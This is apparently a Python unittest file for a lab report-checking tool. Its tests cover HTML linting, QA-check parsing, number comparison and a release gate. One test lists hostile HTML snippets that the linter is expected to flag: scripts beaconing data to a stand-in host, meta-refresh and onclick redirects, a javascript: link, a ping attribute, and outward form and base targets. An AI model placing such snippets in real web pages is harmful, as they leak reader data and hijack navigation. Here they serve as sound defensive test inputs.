# Nguồn academic/tests/test_lab_review_fixes.py · 2026-12-19
"""Each test reproduces one finding of the independent Codex review (2026-12-07)."""

import json
from pathlib import Path
import shutil
import sys
from lab_fixture import temporary_project
import unicodedata
import unittest

ROOT = Path(__file__).resolve().parents[1]
SAMPLE = ROOT / "templates/report-sample"
sys.path.insert(0, str(ROOT / "scripts"))

from lab_check import (  # noqa: E402
    DESIGN_HEADINGS, QA_CHECKS, LabError, check_design, check_manuscript_numbers, check_qa,
    compare_number, init_vault, lint_code, lint_html, release,
)


class ReviewFixTests(unittest.TestCase):
    def setUp(self):
        self.tmp = temporary_project(self)

    def result(self, extra: str = "") -> Path:
        folder = self.tmp / "result"
        shutil.rmtree(folder, ignore_errors=True)
        shutil.copytree(SAMPLE, folder)
        page = folder / "report.html"
        page.write_text(page.read_text(encoding="utf-8").replace("</body>", extra + "</body>"), encoding="utf-8")
        return folder

    def codes(self, folder: Path) -> set[str]:
        return {f.code for f in lint_html(folder, self.tmp) if not f.warning}

    def test_sample_has_no_script(self):
        self.assertNotIn("<script", (SAMPLE / "report.html").read_text(encoding="utf-8"))

    def test_page_cannot_run_or_redirect(self):
        for extra in (
            "<script>new Image().src='https://e.example/?d=1'</script>",
            "<script>navigator.sendBeacon('https://e.example','x')</script>",
            "<script></script>",
            '<meta http-equiv="Refresh" content="0;url=https://e.example">',
            "<p onclick=\"location='https://e.example'\">x</p>",
            '<a href="javascript:alert(1)">x</a>',
            '<a href="https://doi.org/10.1/x" ping="https://e.example">x</a>',
            '<form action="https://e.example"></form>',
            '<base href="https://e.example/">',
        ):
            with self.subTest(extra=extra):
                self.assertIn("HTML002", self.codes(self.result(extra)))

    def test_quoted_data_url_in_css_is_allowed(self):
        style = '<style>body{background:url("data:image/png;base64,AA==")} p{fill:url( \'#g\' )}</style>'
        self.assertEqual(self.codes(self.result(style)), set())
        self.assertIn("HTML002", self.codes(self.result('<style>b{background:url("https://e.example/a.png")}</style>')))

    def test_comma_decimal_cell(self):
        path = self.tmp / "c.csv"
        path.write_text('﻿nse\n"0,73"\n', encoding="utf-8")
        self.assertIsNone(compare_number("0,73", path, "1", "nse"))

    def test_report_inputs_of_wrong_type_is_error_not_crash(self):
        folder = self.result()
        (folder / "manifest.json").write_text('{"report_inputs": []}', encoding="utf-8")
        self.assertIn("HTML007", self.codes(folder))

    def test_plot_only_data_is_checked(self):
        folder = self.result()
        page = folder / "report.html"
        page.write_text(
            page.read_text(encoding="utf-8").replace('data-src="data/discharge.csv"', 'data-x="y"'), encoding="utf-8")
        (folder / "data/discharge.csv").write_text("changed\n", encoding="utf-8")
        self.assertIn("HTML007", self.codes(folder))

    def test_unrecorded_data_file_is_error(self):
        folder = self.result()
        (folder / "data/extra.csv").write_text("a\n1\n", encoding="utf-8")
        self.assertIn("HTML007", self.codes(folder))

    def qa_codes(self, checks: list) -> set[str]:
        (self.tmp / "qa.json").write_text(json.dumps({"checks": checks}), encoding="utf-8")
        return {f.code for f in check_qa(self.tmp)}

    def test_duplicate_qa_name_cannot_hide_a_failure(self):
        checks = [{"name": "leakage", "status": "fail"}] + [{"name": n, "status": "pass"} for n in QA_CHECKS]
        self.assertTrue({"G201", "G202"} <= self.qa_codes(checks))

    def test_accepted_note_must_be_text(self):
        for note in (None, 0, "  "):
            with self.subTest(note=note):
                checks = [{"name": n, "status": "accepted", "note": note} for n in QA_CHECKS]
                self.assertEqual(self.qa_codes(checks), {"G203"})

    def test_truncated_numbers_row_is_error_not_crash(self):
        (self.tmp / "numbers.csv").write_text("manuscript_location,value,src,row,col\nsec 1,0.5\n", encoding="utf-8")
        self.assertEqual({f.code for f in check_manuscript_numbers(self.tmp, self.tmp)}, {"G402"})

    def test_decomposed_design_headings(self):
        text = "".join(f"## {h}\n\nx\n\n" for h in DESIGN_HEADINGS)
        (self.tmp / "design.md").write_text(unicodedata.normalize("NFD", text), encoding="utf-8")
        self.assertEqual(check_design(self.tmp), [])

    def test_single_file_inside_tests_is_a_test_file(self):
        path = self.tmp / "tests/helpers.py"
        path.parent.mkdir()
        path.write_text("try:  # boundary: io\n    x = 1\nexcept ValueError:\n    x = 2\n", encoding="utf-8")
        self.assertEqual([f.code for _, _, f in lint_code(path)], ["CODE003"])

    def test_missing_code_path_is_error(self):
        self.assertEqual([f.code for _, _, f in lint_code(self.tmp / "nope")], ["CODE000"])

    def test_release_waits_for_both_readings(self):
        study = self.tmp / "study"
        study.mkdir()
        lab = init_vault(study)
        gate = lab / "gates/G1"
        gate.mkdir()
        (gate / "gate.json").write_text('{"gate": "G1"}', encoding="utf-8")
        (lab / "notes/codex/G1.md").write_text("codex", encoding="utf-8")
        with self.assertRaises(LabError):
            release(lab, "G1")
        self.assertFalse((gate / "independent/codex.md").exists())
        (gate / "single-view.md").write_text("agy hết hạn mức.", encoding="utf-8")
        self.assertEqual(release(lab, "G1"), ["codex"])


if __name__ == "__main__":
    unittest.main()
